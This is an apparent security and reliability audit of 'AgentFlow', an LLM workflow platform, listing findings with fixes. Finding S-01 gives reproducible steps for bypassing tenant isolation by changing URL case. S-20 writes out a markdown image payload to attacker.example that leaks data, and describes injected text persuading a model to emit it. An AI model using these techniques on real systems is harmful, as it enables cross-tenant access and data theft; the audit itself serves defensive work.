# AgentFlow audit

Audited revision: `c7f3b85` (main), 2026-12-29. Scope: every package and app in the monorepo, migrations 0001 to 0017, infrastructure files, dependencies, tests and documentation.

This document records what is wrong or missing. The order of work is in [ROADMAP.md](ROADMAP.md), the target design in [ARCHITECTURE.md](ARCHITECTURE.md), and the attacker's view in [THREAT_MODEL.md](THREAT_MODEL.md).

> **Disclosure note.** Findings S-01 to S-05 describe unpatched weaknesses with enough detail to exploit them. The repository is public. Do not push this file before milestone M0 has landed.

> **Update, 2026-12-29.** M0 fixes most of the P0 findings below; [STATUS.md](STATUS.md) lists the state of each. The text describes the code at `c7f3b85`, before those fixes, and is kept as the record of what was found.

## 1. Verdict

The durable core is good engineering. Fenced leases, a transactional outbox, journalled LLM responses, explicit side-effect contracts and immutable approval records are implemented carefully and tested against races and crashes.

It is not ready for untrusted clients, and it is not yet a platform. Four things decide that:

1. **Tenant isolation can be bypassed by changing the case of a URL.** One tenant read, modified, cancelled and approved another tenant's work in a reproduction (S-01).
2. **Ordinary operations can destroy a run.** Pausing while a model call is in flight fails the run permanently and discards the paid response (R-01).
3. **Nothing limits what a caller can spend or consume.** Every caller shares the operator's provider keys, with no quota or rate limit (S-02).
4. **Clients cannot run their own code.** Step handlers and tools are closed enums compiled into the server, and the only external write target is a table in AgentFlow's own database (D-01). There is also no licence, so nobody has the right to use the code (D-02).

Items 1 and 2 are small fixes. Item 4 is the main product investment.

## 2. How to read the findings

**Evidence** says how each finding was established:

- **Reproduced**: a script exercised the real API or worker code against an isolated PostgreSQL 17 and Redis 7, and the described result was observed.
- **Measured**: as above, with numbers. One development machine, small samples. These show the shape of a problem and are not benchmarks.
- **Inspection**: read from the code and not executed.

**Priority** combines security risk, business impact and technical importance:

| Priority | Meaning |
|---|---|
| P0 | Must be fixed before any untrusted client can reach the system, or before anyone can legally use it |
| P1 | Required for a production service with paying customers |
| P2 | Important for quality, scale or adoption; does not block a controlled launch |
| P3 | Optional or opportunistic |

## 3. Baseline: what was run

| Check | Result |
|---|---|
| `pnpm -r typecheck` | Pass |
| Unit tests | 356 passed in 29 files |
| Integration tests (isolated containers, three parallel parts) | 71 passed, 6 live-provider tests skipped |
| Console tests (`pnpm test:e2e`) | 10 passed |
| `docker build` of `infra/docker/Dockerfile` | Succeeded. 1.2 GB image, runs as uid 0, no health check. Runtime package imports inside it |
| `pnpm audit` | 21 advisories: 3 critical, 5 high, 12 moderate, 1 low |
| Secret patterns in git history | No matches for common Google, Groq, OpenAI, GitHub or private-key formats |
| Production dependency licences | All permissive (MIT, Apache-2.0, ISC, BSD, OFL fonts, 0BSD). No copyleft found |

Every test passed while findings S-01, R-01, R-02 and R-03 were present. The suite is strong on crash recovery and does not cover path normalisation, control changes during a model call, or alias resolution.

Not run: live Gemini and Groq calls (they spend tokens), the evaluation campaigns, multi-host tests, and any external penetration test.

## 4. Strengths to preserve

- **Queue delivery never authorises work.** Workers claim in PostgreSQL under a fencing epoch, so losing Redis loses no work.
- **Transactional outbox.** Run state and dispatch intent commit together.
- **LLM journal.** A crash after the provider responds replays the stored response and does not pay twice.
- **Honest ambiguity.** An unsafe write with an unknown outcome waits for a human and is never resent automatically.
- **Database-enforced immutability** for approvals, side effects, provider calls and research sources (migrations 0004, 0006, 0007, 0010, 0014).
- **Parameterised SQL throughout**, constant-time token comparison, and markdown rendered without raw HTML.
- **Owner-scoped creation keys.** I suspected cross-tenant collisions here and tested for them. `apps/api/src/app.ts:242-246` hashes the owner into the key, and two tenants using the same key each got their own run.
- **Evidence discipline.** Measured campaigns and simulator output are labelled separately.

## 5. Security findings

| ID | Priority | Finding | Evidence |
|---|---|---|---|
| S-01 | P0 | Tenant isolation bypass through URL case or a trailing slash | Reproduced |
| S-02 | P0 | No quotas or rate limits; all tenants share the operator's provider keys | Inspection |
| S-03 | P0 | Known-vulnerable runtime dependencies | `pnpm audit` |
| S-04 | P0 | One client can stall the API through login requests | Measured |
| S-05 | P0 | Fault injection is reachable in the production worker | Inspection |
| S-06 | P0 | Compose publishes PostgreSQL with default credentials and Redis with none | Inspection |
| S-07 | P1 | Sessions survive password rotation and are stored in the clear | Reproduced |
| S-08 | P1 | No API key lifecycle, users, organisations or granular roles | Inspection |
| S-09 | P1 | No audit trail for authentication, access or administration | Inspection |
| S-10 | P1 | `trust proxy` is unset, so login throttling degrades behind a load balancer | Inspection |
| S-11 | P1 | Isolation has one layer, with no database backstop | Inspection |
| S-12 | P1 | The run owner can approve their own run; an outside reviewer cannot act | Inspection |
| S-13 | P1 | No supply-chain controls: no CI, SBOM, image signing or update automation | Inspection |
| S-14 | P1 | Containers run as root with development dependencies | Reproduced |
| S-15 | P2 | No security response headers and no request id | Reproduced |
| S-16 | P2 | Prompt injection has no platform-level mitigations beyond read-only agent tools | Inspection |
| S-17 | P2 | Reconciliation does not record who decided | Inspection |
| S-18 | P2 | `audit_events` can be modified; other evidence tables cannot | Inspection |
| S-19 | P2 | The CLI stores tokens in plaintext | Inspection |
| S-20 | P1 | Reports load remote images, which can leak data | Reproduced in part |

### S-01: Tenant isolation bypass (P0, reproduced)

`apps/api/src/app.ts:166-194` checks ownership once, in middleware, by matching a case-sensitive regular expression against `request.path`. Express matches routes without regard to case or a trailing slash. A request to `/Runs/<id>` skips the check and still reaches the handler, and handlers do not check again.

Two tenants, tenant B acting on tenant A's resources:

| Request by tenant B | Result | Same request, normal casing |
|---|---|---|
| `GET /Runs/:id` | 200, run input returned | 404 |
| `GET /RUNS/:id/history` | 200 | 404 |
| `GET /Workflows/:id` | 200 | 404 |
| `POST /Workflows/:id/versions` | 201, new version created | 404 |
| `POST /runs/` with A's version | 201, run created | 404 |
| `POST /Runs/:id/cancel` | 200, run cancelled | 404 |
| `POST /Approvals/:id/decisions` | 200, recorded as decided by tenant B | 404 |

`/Tool-executions/:id/reconcile` has the same structure and was not separately exercised. An attacker needs a valid account and a resource UUID. UUIDs are random but appear in URLs, logs and exports, so they are not a control.

**Fix.** Remove the path-matching middleware. Make every data-access function take the caller's tenant and put it in the SQL predicate, so an unscoped read cannot be written by accident. Turn on case-sensitive and strict routing as defence in depth. Add a test that enumerates every registered route and asserts cross-tenant denial for each path variant.

### S-02: No quotas or rate limits (P0)

The only limiter is on failed logins. Any authenticated caller can create unlimited runs of up to 20 steps, with 1 MB inputs, against any registered provider using the operator's API key. Provider and model are free strings in the workflow definition. Per-run budgets exist, but the caller sets them and may leave them out.

**Fix.** Per-tenant request rate limits, concurrent-run and queued-run caps, a monthly token and cost ceiling enforced beside `enforceRunBudget`, an operator allowlist of provider and model pairs, and later per-tenant provider keys.

### S-03: Vulnerable runtime dependencies (P0)

High-severity advisories with a path into a running API or worker:

| Package | Path | Fixed in |
|---|---|---|
| `zod` 3.23.8 | API request validation | 4.6.6 |
| `body-parser` | Express, parses bodies before authentication | 2.4.0 |
| `ws` | `@google/genai`, `@dbos-inc/dbos-sdk` | 8.23.0 |

The three critical advisories are in development tooling (`tinypool` through Vitest, and the Vite development server). They matter to contributors and CI, and because the console currently has no hosting method other than the Vite dev server. The zod upgrade crosses a major version and needs the full test suite. I have not assessed whether each advisory is exploitable in AgentFlow's specific usage.

### S-04: Login requests stall the API (P0, measured)

`apps/api/src/auth.ts:28-42` uses `scryptSync`, which blocks the event loop. The throttle key is IP plus username (`auth.ts:139`), so varying the username avoids it. Sixty parallel logins from one address with distinct usernames were all processed. During that time a `/health` request took 2.7 s and the event loop stalled for up to 2.3 s. The API process also runs the dispatcher and scheduler, so they stall too.

**Fix.** Use asynchronous `scrypt` with bounded concurrency, and add a per-IP ceiling beside the existing key.

### S-05: Fault injection in production (P0)

`apps/worker/src/main.ts:4,49-50` imports hooks from the evaluation package and reads `AGENTFLOW_FAULT_PLAN`, which can make the worker kill itself at a chosen point. Scripted test providers are always registered (`main.ts:32-34`). Reaching this needs control of the environment, so it is a hardening failure more than a remote exploit. It is P0 because the fix is trivial and the consequence is a deliberate crash switch in production.

**Fix.** A separate evaluation entry point that wires hooks and scripted providers. The production entry point must not import the evaluation package.

### S-06: Exposed default infrastructure (P0)

`docker-compose.yml` publishes PostgreSQL (`agentflow`/`agentflow`) on 5432 and Redis without a password on 6379, on every host interface. `packages/config/src/index.ts:28,30` falls back to those development URLs even when `NODE_ENV=production`.

**Fix.** Bind to `127.0.0.1` in development, provide a separate production Compose file with required secrets, and refuse to start in production without explicit URLs.

### S-07: Sessions (P1, reproduced)

A session created before an admin password change still authenticated afterwards. The `web_sessions.id` column holds the raw cookie value, so read access to the database or a backup yields usable sessions for up to seven days. The fix is to store a SHA-256 of the token, revoke sessions when the password changes, and add an idle timeout.

### S-08, S-09, S-11: Identity, audit and isolation depth (P1)

Callers are either entries in an environment variable, where adding or revoking one requires a restart, or a single web admin. Tenancy is one text column, `workflows.owner_id`. There are two role strings. There is no record of logins, denied requests or credential changes. PostgreSQL row-level security is not used, so one missed predicate is a breach, as S-01 shows. The design for all three is in [ARCHITECTURE.md](ARCHITECTURE.md) section 5.

### S-10: Reverse proxies (P1)

Express is never told to trust a proxy, so behind one `request.ip` is the proxy's address. The throttle key then reduces to the username alone, and anyone can lock out the admin. The code comment at `auth.ts:100-102` names this as the outcome it means to avoid. `request.secure` is also false behind TLS termination, although `NODE_ENV=production` still sets the cookie's secure flag.

### S-12: Approvals lack separation of duties (P1)

The ownership check admits only the run's owner, and the role check then applies to that same person. An owner with the reviewer role approves their own work, and a real reviewer with a different identity receives 404. Organisations fix the second half. The first needs an explicit "requester may not approve" policy on the step.

### S-16: Prompt injection (P2 now, P1 once custom tools exist)

The current exposure is small and well contained: agent tools must be read-only and writes sit behind separate steps and approvals. That is the right model and should be kept. The risk grows as soon as tenants register tools that write or call the network. See [THREAT_MODEL.md](THREAT_MODEL.md) section 5.

### S-20: Remote images in reports (P1)

`apps/web/src/components/report/ReportMarkdown.tsx` replaces several markdown elements but not images, and the console sets no content security policy. Rendering a report that contains `![x](https://attacker.example/p.png?d=...)` through the same markdown library produces an ordinary `<img>` tag. If injected text persuades a model to write such an image with data in the URL, opening the report sends that data to the attacker. The PDF renderer blocks requests outside the console origin, so it is not affected. I confirmed the rendered tag, not a full attack through a model.

**Fix.** Render images as links or allow only known origins, and add a content security policy with `img-src 'self' data:`.

### Checked, no finding

- **SQL injection:** none found. Dynamic SQL fragments are constants.
- **Stored XSS:** none found. Report markdown is rendered without raw HTML, and `javascript:` links are removed.
- **SSRF:** no tenant-controlled URL is fetched today. The PDF renderer restricts requests to the console origin. The unused `createHttpTargetValidator` in the harness has no DNS-rebinding protection and must not be reused as is for webhooks or HTTP tools.
- **CSRF:** the session cookie is `SameSite=Lax` and state changes use POST. An Origin check should be added before the console is hosted beside other subdomains.

## 6. Reliability and correctness findings

| ID | Priority | Finding | Evidence |
|---|---|---|---|
| R-01 | P0 | Pausing during a model call fails the run and discards the response | Reproduced |
| R-02 | P0 | The cost budget is not enforced when the provider reports a different model id | Reproduced |
| R-03 | P1 | Transient database and network errors are treated as permanent | Reproduced |
| R-04 | P1 | Dispatch recovery floods the queue whenever a backlog exceeds 10 s | Measured |
| R-05 | P1 | A poisoned outbox row is retried forever and can block the head of the queue | Inspection |
| R-06 | P1 | All repairs share one transaction | Inspection |
| R-07 | P1 | `/ready` hangs when Redis is unavailable | Reproduced |
| R-08 | P1 | Truncated and filtered model output counts as success | Reproduced |
| R-09 | P2 | Losing a lease does not stop the work in progress | Inspection |
| R-10 | P2 | Agent tool calls have no enforced timeout | Inspection |
| R-11 | P2 | A concurrent retry with the same `creationKey` can return 409 | Reproduced |
| R-12 | P2 | Usage is lost when a response fails harness validation | Inspection |
| R-13 | P2 | A run lives at most 24 h, but an approval may be given 30 days | Inspection |
| R-14 | P2 | Two workers can share one `WORKER_ID` | Inspection |

### R-01: Pause destroys the run (P0, reproduced)

`completeHarnessLlmOperation` accepts a response only if `control === "RUN"` (`packages/runtime/src/index.ts:3535`). Pausing sets `PAUSE_REQUESTED`, so a response that arrives next is rejected with `ConflictError`. That error is not a known class, so it is classified `PERMANENT` and the run ends.

Observed: lifecycle `FAILED`, error `UNHANDLED_OPERATION_ERROR: Provider response rejected by lease fencing`, and `resume` answered 409. The control run without a pause succeeded. Model calls are the longest part of a run, so this is the most likely moment for someone to press Pause. It also contradicts README section 13.9, which says control applies at operation boundaries. `completeOperation` already accepts `PAUSE_REQUESTED`; the harness functions at `index.ts:3496`, `3694` and `3775` do not.

**Fix.** Accept in-flight work while a pause is pending, and park when the running step finishes. A step with several model or tool calls completes them all first: parking between calls would need a new resumable state inside a step.

### R-02: Cost budget fails open (P0, reproduced)

Usage is recorded under the model id the provider reports, while prices are snapshotted under the id the workflow requested. When they differ the price lookup misses, and `evaluateRunBudget` adds nothing (`index.ts:2907-2908`). With a $0.01 budget and a call priced at $2.00, the run ended `BUDGET_EXCEEDED` when the ids matched. When the provider reported `model-x-001` for `model-x`, it ended `SUCCEEDED` with a recorded cost of $0. Providers commonly resolve aliases to dated versions. I have not confirmed whether the two configured live models currently do.

**Fix.** Price by requested model, record both ids, and stop the run when a cost-limited call cannot be priced. Decide explicitly what a cost-limited run does with calls whose usage the provider did not report. Today they are counted and not charged, which README section 11 documents.

### R-03: Transient errors are fatal (P1, reproduced)

`classifyOperationError` (`index.ts:1643-1675`) returns `PERMANENT` for every unrecognised error. A deadlock (`40P01`), a connection reset and a database shutdown (`57P01`) were all classified as non-retryable. If the database restarts and recovers before the failure is settled, the affected run fails without using its retry policy.

**Fix.** Map known PostgreSQL classes (`08`, `40`, `53`, `57P`) and network codes to `TRANSIENT`. Ambiguous external writes must keep going to `UNKNOWN`.

### R-04: Dispatch recovery amplifies backlogs (P1, measured)

`repairScheduling` treats a step that has been `READY` for longer than `DISPATCH_RECOVERY_MS` (10 s) after publication as a lost delivery. A step that is only waiting for a free worker looks the same. Recovery increments its generation, which invalidates the queued job, and publishes another one.

Sixty runs, two worker slots, every interval scaled to one tenth of the default, one trial each:

| Dispatch recovery | Queue deliveries | Discarded as stale | Outbox rows | Time |
|---|---|---|---|---|
| 1 s (scaled default) | 448 | 388 | 448 | 20.1 s |
| 60 s (control) | 60 | 0 | 60 | 18.1 s |

I expected starvation of the oldest runs and did not observe it; every run finished in both trials. What was observed is 7.5 times the deliveries, with outbox and audit rows growing for as long as the backlog lasts. Behaviour under a larger or sustained backlog is untested.

**Fix.** Ask the queue whether the job still exists before recovering it, or republish the same generation and rely on the job id for deduplication.

### R-05, R-06: Dispatcher and repair (P1)

The dispatcher (`apps/api/src/outbox.ts:20-60`) records errors but applies no backoff and has no dead-letter state. Twenty-five permanently failing rows at the head would stop all dispatch. `repairScheduling` (`index.ts:2236`) processes approvals, deadlines, cancellations, leases and lost deliveries in one transaction, so one failing row rolls back every repair and repeats on the next tick. Its deadline query (`index.ts:2287-2293`) also omits `SKIP LOCKED`, so replicas wait for each other.

### R-08: Truncated output (P1, reproduced)

An empty response with `finishReason` of `length` or `content_filter` completes the step and the run as `SUCCEEDED`, and later steps build on it. The step should fail with a specific code unless the author opts in to partial output.

### R-13: Long waits (P2)

The run deadline defaults to 5 minutes and is capped at 24 hours. A human approval that takes a weekend cannot work at any setting, even though the approval schema permits 30 days. Time spent waiting for approval should not count against the execution deadline.

## 7. Performance and scale findings

| ID | Priority | Finding | Evidence |
|---|---|---|---|
| P-01 | P1 | Listing runs slows in proportion to the owner's history | Measured |
| P-02 | P1 | Dispatch is limited to about 50 steps per second per API process | Arithmetic |
| P-03 | P1 | One global queue, so one tenant can delay all others | Inspection |
| P-04 | P1 | No retention: history, outbox, checkpoints and heartbeats grow without limit | Inspection |
| P-05 | P1 | No statement timeout; fixed pool of 10 connections | Inspection |
| P-06 | P2 | Run state is stored several times | Inspection |
| P-07 | P2 | The API process also runs the dispatcher, scheduler, migrations and a headless browser | Inspection |
| P-08 | P2 | PDF rendering has no concurrency limit and starts a browser per request | Inspection |
| P-09 | P2 | The console polls every 1.5 s | Inspection |

**P-01.** `listRuns` (`index.ts:392-475`) aggregates steps, usage and replays for every matching run before it applies the limit, and does so twice, for the page and for the count. No index covers `workflow_runs(workflow_version_id, created_at)`. Median of five requests to `GET /runs?limit=100`, nine steps per run, no usage rows:

| Runs owned | Latency |
|---|---|
| 1,000 | 18 ms |
| 10,000 | 124 ms |
| 50,000 | 763 ms |

The console polls this endpoint. The fix is to choose the page first, use keyset pagination, and aggregate only the rows shown.

**P-02.** Each tick publishes at most 25 rows and then sleeps 500 ms. This is a ceiling from the code, not a measurement. Looping while a full batch is returned removes it.

**P-06.** A step's input, its output and the checkpoint each hold the accumulated state. A nine-step run with a large input stores it many times. Measure this on real workloads before changing it.

## 8. Operability findings

| ID | Priority | Finding | Evidence |
|---|---|---|---|
| O-01 | P0 | No CI. Nothing runs the tests on a change | Inspection |
| O-02 | P1 | Logs are unstructured `console` calls, with no correlation id | Inspection |
| O-03 | P1 | Tracing only. No metrics and no alerting signals | Inspection |
| O-04 | P1 | The image is 1.2 GB, single-stage, runs as root, and has no health check or production environment | Measured |
| O-05 | P1 | The console has no production hosting method | Inspection |
| O-06 | P1 | No backup, restore, upgrade or incident documentation | Inspection |
| O-07 | P1 | API and workers both run migrations at start, so every process needs schema-owner rights | Inspection |
| O-08 | P2 | PDF export depends on a development dependency and an installed Chromium the image lacks | Inspection |

The Dockerfile's manifest list omits `packages/ui` and `apps/demo` even though its own comment says every manifest is required. I expected the frozen install to fail, but the image built. This is an inconsistency to tidy, not a broken build.

## 9. Developer platform and product findings

| ID | Priority | Finding |
|---|---|---|
| D-01 | P0 for launch | No extension mechanism. Handlers and tools are closed enums; the publish tools write to an internal table |
| D-02 | P0 | No licence on a public repository, so nobody may legally use, modify or distribute it |
| D-03 | P1 | No API versioning and no OpenAPI description |
| D-04 | P1 | No SDK. `packages/shared` is private and uncompiled |
| D-05 | P1 | No webhooks or event stream |
| D-06 | P1 | No MCP server |
| D-07 | P1 | The CLI cannot be published: it is private and runs through `tsx` |
| D-08 | P2 | Workflows are strictly linear, with 1 to 20 steps and no branching, parallelism or sub-workflows |
| D-09 | P2 | No replay or fork from a checkpoint, no schedules, no signals |
| D-10 | P2 | No templates beyond the reference workflow |
| D-11 | P2 | No contributor guide, changelog or issue templates |

**D-01 is the commercial blocker.** AgentFlow can only run its own demonstration. README section 11 says so plainly. Until a developer can execute their own step, an SDK, MCP server or billing system has nothing valuable to expose.

## 10. Console findings

The visual design is restrained and consistent and avoids the generic dashboard look. It needs product depth more than a restyle.

| ID | Priority | Finding |
|---|---|---|
| U-01 | P1 | No screens for members, API keys, environments, limits or audit log (the backend is also missing) |
| U-02 | P1 | A run has no timeline. Durations, waits, retries and overlaps must be read from separate lists |
| U-03 | P2 | No log or event stream; updates arrive by polling |
| U-04 | P2 | Only the reference workflow can be started comfortably; there is no input form for others |
| U-05 | P2 | No first-run path from an empty account to a completed run |
| U-06 | P2 | The Reconcile dialog has no end-to-end test |

I reviewed the console from the committed screenshots, the source and the passing browser tests. I did not run an accessibility audit or test with users.

## 11. Maintainability findings

| ID | Priority | Finding |
|---|---|---|
| M-01 | P2 | `packages/runtime/src/index.ts` is 4,107 lines and holds every state transition. The single home is right; the single file is not |
| M-02 | P2 | Fencing predicates are written by hand in each function. R-01 is a direct result of two versions disagreeing |
| M-03 | P2 | Reference workflow code is compiled into the API and the worker |
| M-04 | P2 | Bearer authentication is implemented twice in `auth.ts` |
| M-05 | P3 | README section 13.5 states 320 unit and 64 integration tests. The current counts are 356 and 71 |
| M-06 | P3 | Early design notes in the root directory describe software that was never built |
| M-07 | P3 | Several dependencies are a major version behind, including `@google/genai` and Fontsource |

## 12. What not to change

- **Do not replace the engine** with Temporal, DBOS or another runtime. The core works, and its side-effect and journalling semantics are the product's distinguishing feature.
- **Do not split into microservices.** Separate process roles from one codebase give the needed scaling.
- **Do not replace BullMQ yet.** Its limits have not been reached; the bottlenecks found are in how it is used.
- **Do not run customer code inside AgentFlow's processes.** See decision 3 in [ARCHITECTURE.md](ARCHITECTURE.md).

## 13. Limits of this audit

- One reviewer, one machine, no external penetration test. Absence of a finding is not proof of safety.
- Load results use small samples and compressed timings. They need repeating in the load-test harness planned for M1.
- Provider alias behaviour was reproduced with a fake provider.
- Legal, tax and privacy-law questions were not assessed.
